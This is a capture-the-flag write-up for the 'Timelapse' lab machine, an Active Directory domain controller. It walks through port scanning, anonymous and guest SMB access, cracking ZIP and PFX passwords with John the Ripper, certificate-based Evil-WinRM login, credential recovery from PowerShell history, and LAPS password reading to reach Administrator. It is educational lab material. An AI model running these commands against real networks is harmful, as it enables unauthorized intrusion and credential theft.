### 1. Reconnaissance

#### 1.1 Port scanning

As a first step, we run a port scan with Nmap to identify which ports are open on the target machine. This lets us know which services are available and gives us an initial idea of how the system is set up.

```
nmap -p- --open -Pn -n -sS -T5 10.129.116.15 -oN scan
```

**Result:**

```
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5986/tcp  open  wsmans
9389/tcp  open  adws
49667/tcp open  unknown
49673/tcp open  unknown
49674/tcp open  unknown
49695/tcp open  unknown
59035/tcp open  unknown
```

As we can see, the scan returns several open ports tied to different services. Some of them are especially interesting, such as Kerberos (88), LDAP (389) and SMB (445), since they are usually present in Active Directory environments.

We also find some ports whose service could not be identified by Nmap.

With this information we already have a first idea of the services that might be running on the machine. Now we will perform a more detailed enumeration to gather additional information and get to know the environment better.

#### 1.2 Deep enumeration

Before performing a more detailed enumeration, we will extract the ports we found in the previous scan and store them in a variable called `ports`. This way we avoid having to type each port manually when running the next scan.

```
ports=$(cat scan | sed -n "7,24p" | cut -d"/" -f1 | tr '\n' ',' | sed 's/,$//')

echo $ports
```

Running `echo $ports`, we can confirm that the ports were saved correctly:

```
53,88,135,139,389,445,464,593,636,3268,3269,5986,9389,49667,49673,49674,49695,59035
```

Once we have all the ports identified, we run a second Nmap scan using the service, version detection and NSE script options. This will let us get more detailed information about the services running on each port.

```
nmap -p$ports -Pn -n -T5 $target -sSVC -oN scan2
```

**Result:**

```
PORT      STATE SERVICE           VERSION
53/tcp    open  domain            Simple DNS Plus
88/tcp    open  kerberos-sec      Microsoft Windows Kerberos (server time: 2026-12-18 00:03:10Z)
135/tcp   open  msrpc             Microsoft Windows RPC
139/tcp   open  netbios-ssn       Microsoft Windows netbios-ssn
389/tcp   open  ldap              Microsoft Windows Active Directory LDAP (Domain: timelapse.htb0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http        Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ldapssl?
3268/tcp  open  ldap              Microsoft Windows Active Directory LDAP (Domain: timelapse.htb0., Site: Default-First-Site-Name)
3269/tcp  open  globalcatLDAPssl?
5986/tcp  open  ssl/http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_ssl-date: 2026-12-18T00:04:38+00:00; +7h59m58s from scanner time.
| tls-alpn:
|_  http/1.1
| ssl-cert: Subject: commonName=dc01.timelapse.htb
| Not valid before: 2021-10-25T14:05:29
|_Not valid after:  2022-10-25T14:25:29
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf            .NET Message Framing
49667/tcp open  msrpc             Microsoft Windows RPC
49673/tcp open  ncacn_http        Microsoft Windows RPC over HTTP 1.0
49674/tcp open  msrpc             Microsoft Windows RPC
49695/tcp open  msrpc             Microsoft Windows RPC
59035/tcp open  msrpc             Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Reviewing the results, we find quite interesting information. For example:

- **Port 53 (DNS):** uses Simple DNS Plus, a service related to domain name resolution.
- **Port 88 (Kerberos):** uses Microsoft Windows' Kerberos authentication service.
- **Port 389 (LDAP):** Nmap identifies Microsoft Active Directory LDAP and reveals the domain `timelapse.htb`.
- **Port 445 (SMB):** we find Microsoft Windows' file sharing service.
- **Port 5986 (WinRM):** uses Microsoft HTTPAPI and has an SSL certificate whose Common Name is `dc01.timelapse.htb`.

Another important detail appears in the scan's general information: the machine name is `DC01` and the operating system is Windows.

With all this data we can identify that we are facing an **Active Directory** environment, where `DC01` appears to be the domain controller.

In addition, the scan shows that SMB has message signing enabled and required (SMB Signing). This information will also be useful during the next enumeration stages.

Now that we know the services better and have identified the domain `timelapse.htb`, we can keep investigating the environment looking for information that lets us move forward.

#### 1.3 SMB service enumeration

We continue with the enumeration of the SMB service, which lets you share files and folders within a network.

Our goal is to check whether we can access the machine's shares using credential-less connections, first through anonymous authentication and then with the `guest` user.

**First we try with the anonymous user:**

```
nxc smb $target -u '' -p '' --shares
```

**Result:**

<img src="/budahacksecurity/uploads/md_images/timelapse/timelapse1.png" style="max-width:100%; border-radius:8px;">

As we can see, anonymous authentication was accepted, but we do not have permission to enumerate the shared folders. For this reason, we will run another test using the `guest` user and an empty password.

**Now we try with the guest user:**

```
nxc smb $target -u 'guest' -p '' --shares
```

**Result:**

<img src="/budahacksecurity/uploads/md_images/timelapse/timelapse2.png" style="max-width:100%; border-radius:8px;">

This time we manage to enumerate the shares correctly.

We observe that there are several shared folders, but the one that catches our attention the most is **Shares**, since our `guest` user has read permission (`READ`).

This means we can view the content of that share, so it will be our next point of investigation.

##### 1.3.1 Accessing the share

Once we have identified the `Shares` share with read permission, we will connect using `smbclient` to explore its content.

```
smbclient -U "guest" //$target/Shares
```

On connecting, we find ourselves inside an interactive SMB console. We use the `dir` command to list the available files and folders.

```
smb: \> dir

  .                                   D        0  Mon Oct 25 11:39:15 2021
  ..                                  D        0  Mon Oct 25 11:39:15 2021
  Dev                                 D        0  Mon Oct 25 15:40:06 2021
  HelpDesk                            D        0  Mon Oct 25 11:48:42 2021
```

We observe that there are two folders: `Dev` and `HelpDesk`.

Let's review the `Dev` folder first:

```
smb: \> cd dev
smb: \dev\> dir

  .                                   D        0  Mon Oct 25 15:40:06 2021
  ..                                  D        0  Mon Oct 25 15:40:06 2021
  winrm_backup.zip                    A     2611  Mon Oct 25 11:46:42 2021
```

Inside we find a file called `winrm_backup.zip`. From its name, we can suspect that it is related to a backup of information used to access via WinRM.

We proceed to download it using the `get` command:

```
smb: \dev\> get winrm_backup.zip
getting file \dev\winrm_backup.zip of size 2611 as winrm_backup.zip
```

Once downloaded, we leave the SMB console and check the content of the ZIP file:

```
unzip winrm_backup.zip
```

The system asks us for a password to extract the file `legacyy_dev_auth.pfx`. Since we don't have it, the extraction cannot be completed.

```
[winrm_backup.zip] legacyy_dev_auth.pfx password:
skipping: legacyy_dev_auth.pfx incorrect password
```

This tells us that the ZIP file is password-protected and that we need to identify the password to access its content.

The next step will be to analyze the file and obtain its hash to study the possibility of recovering the password using tools like John the Ripper or Hashcat.

#### 1.4 Password cracking

As we saw earlier, the `winrm_backup.zip` file is password-protected and we cannot extract its content directly.

To continue, we will use **zip2john**, a tool that lets you extract the hash from password-protected ZIP files and prepare it for analysis with John the Ripper.

```
zip2john winrm_backup.zip > hash
```

Running the command, we obtain the hash and save it to a file called `hash`. This file will later be used by John the Ripper.

**Now we proceed to use John the Ripper to try to recover the password:**

```
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

In this command we use `rockyou.txt`, a well-known password list containing different combinations that John will try until it finds a match.

**Result:**

```
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
supremelegacy    (winrm_backup.zip/legacyy_dev_auth.pfx)
1g 0:00:00:00 DONE (2026-12-17 12:51) 1.587g/s 5513Kp/s 5513Kc/s 5513KC/s surkerior..superkebab
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

As we can see, John the Ripper managed to find a match and recover the password: `supremelegacy`.

##### 1.4.1 Cracking the PFX file password

After recovering the ZIP file password, we manage to extract its content and find a file called `legacyy_dev_auth.pfx`.

When trying to inspect its content using OpenSSL, we observe that it is also password-protected.

```
openssl pkcs12 -info -in legacyy_dev_auth.pfx
```

**Result:**

```
Enter Import Password:
MAC: sha1, Iteration 2000
MAC length: 20, salt length: 20
Mac verify error: invalid password?
```

As we can see, OpenSSL asks for a password and cannot verify it. This tells us that we need to obtain the password for the PFX file.

To do this, we use **pfx2john**, a tool that lets you extract the hash from PFX files and prepare it for analysis with John the Ripper.

```
pfx2john legacyy_dev_auth.pfx > hash_pfx
```

Once we have the hash, we use John the Ripper again together with the `rockyou.txt` password list:

```
john --wordlist=/usr/share/wordlists/rockyou.txt hash_pfx
```

**Result:**

```
Using default input encoding: UTF-8
Loaded 1 password hash (pfx, (.pfx, .p12) [PKCS#12 PBE (SHA1/SHA2) 256/256 AVX2 8x])
Cost 1 (iteration count) is 2000 for all loaded hashes
Cost 2 (mac-type [1:SHA1 224:SHA224 256:SHA256 384:SHA384 512:SHA512]) is 1 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
thuglegacy       (legacyy_dev_auth.pfx)
1g 0:00:00:30 DONE (2026-12-17 14:05) 0.03262g/s 105440p/s 105440c/s 105440C/s thuglife06..thsco04
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

This time, John the Ripper managed to find a match and recover the PFX file password: `thuglegacy`.

### 2. Exploitation

Now that we recovered the PFX file password, we can access its content using OpenSSL.

```
openssl pkcs12 -info -in legacyy_dev_auth.pfx
```

Entering the password `thuglegacy`, OpenSSL lets us view the information stored inside the file.

Among the data obtained we find:

- An encrypted private key (`ENCRYPTED PRIVATE KEY`).
- A digital certificate (`CERTIFICATE`).
- The name associated with the certificate: `Legacyy`.
- The associated email: `legacyy@timelapse.htb`.

This is interesting because the file contains a digital certificate and its corresponding private key, elements we can investigate to use in an authentication process.

#### 2.1 Preparing the certificate for WinRM

To continue, we will separate the certificate and the private key from the PFX file using OpenSSL. This will let us have both elements in independent files.

First we extract the public certificate:

```
openssl pkcs12 -in legacyy_dev_auth.pfx -clcerts -nokeys -out cert.pem
```

Then we extract the private key:

```
openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -nodes -out key.pem
```

During this process, OpenSSL will ask for the PFX file password.

Once we have both files, we can investigate their use with Evil-WinRM, a tool that lets you establish remote connections to Windows machines through the WinRM service.

It is important to keep in mind that certificate-based authentication depends on the server's configuration and the authentication mechanisms it has enabled.

```
evil-winrm -i $target -S -c cert.pem -k key.pem
```

We obtain the `legacyy` user flag.

### 3. Post-Exploitation

Once we have the remote session as the user `legacyy`, we begin enumerating the system looking for information that lets us identify possible paths to obtain administrative privileges.

#### 3.1 Reviewing the PowerShell history

During enumeration we decided to check whether PowerShell had saved a history of the previously executed commands.

To find the file's location we use:

```
(Get-PSReadLineOption).HistorySavePath
```

The system returned the following path:

```
C:\Users\legacyy\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

Reviewing the directory we find a file called `ConsoleHost_history.txt`. We proceeded to inspect its content:

```
type ConsoleHost_history.txt
```

Among the recorded commands we find a series of instructions related to creating a remote session using alternative credentials:

```
$p = ConvertTo-SecureString 'E3R$Q62^12p7PLlC%KWaxuaV' -AsPlainText -Force
$c = New-Object System.Management.Automation.PSCredential ('svc_deploy', $p)
invoke-command -computername localhost -credential $c -port 5986 -usessl -SessionOption $so -scriptblock {whoami}
```

This allowed us to identify the credentials of the user `svc_deploy`.

**Note:** although the password is converted to a `SecureString` object during the command's execution, in the history it was originally stored in plain text.

#### 3.2 Enumerating the svc_deploy user

After identifying the credentials, our next step was to investigate which groups this account belongs to and learn what permissions it has within the domain.

To do this we run:

```
net user svc_deploy
```

Among the information obtained we find:

```
Account active               Yes

Local Group Memberships      *Remote Management Use
Global Group memberships     *LAPS_Readers          *Domain Users
```

The most important part of this result is that `svc_deploy` belongs to the **LAPS_Readers** group.

This caught our attention because LAPS (Local Administrator Password Solution) manages the passwords of the local administrator accounts of domain-joined machines.

Therefore, we investigated whether this account had permission to read those passwords.

#### 3.3 Obtaining the password through LAPS

To check this we used NetExec with its `laps` module:

```
nxc ldap 10.129.116.15 -d timelapse.htb -u svc_deploy -p 'E3R$Q62^12p7PLlC%KWaxuaV' --module laps
```

The result confirmed that the credentials were valid and that we could read the LAPS information:

<img src="/budahacksecurity/uploads/md_images/timelapse/timelapse3.png" style="max-width:100%; border-radius:8px;">

This way we obtained the LAPS-managed password for the `DC01` machine.

#### 3.4 Access as Administrator

With the password obtained, we tried to log in through Evil-WinRM using the `Administrator` account:

```
evil-winrm -i 10.129.116.15 -u Administrator -p '<LAPS_password>' -S
```

<img src="/budahacksecurity/uploads/md_images/timelapse/timelapse4.png" style="max-width:100%; border-radius:8px;">

This way we gained access as `Administrator` and were able to read the `root` flag, completing the Timelapse machine.
